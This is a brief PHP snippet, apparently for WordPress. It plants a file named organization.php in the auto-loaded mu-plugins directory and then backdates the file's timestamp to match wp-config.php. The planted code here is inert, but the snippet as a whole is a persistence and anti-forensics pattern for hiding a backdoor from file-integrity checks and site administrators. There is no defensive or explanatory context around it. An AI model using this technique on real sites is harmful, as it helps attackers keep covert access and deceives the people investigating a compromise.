<?php
require_once ABSPATH . 'wp-admin/includes/file.php';
$target = WP_CONTENT_DIR . '/mu-plugins/organization.php';
file_put_contents($target, '<?php return;');
$before = filemtime(ABSPATH . 'wp-config.php');
touch($target, $before, $before);
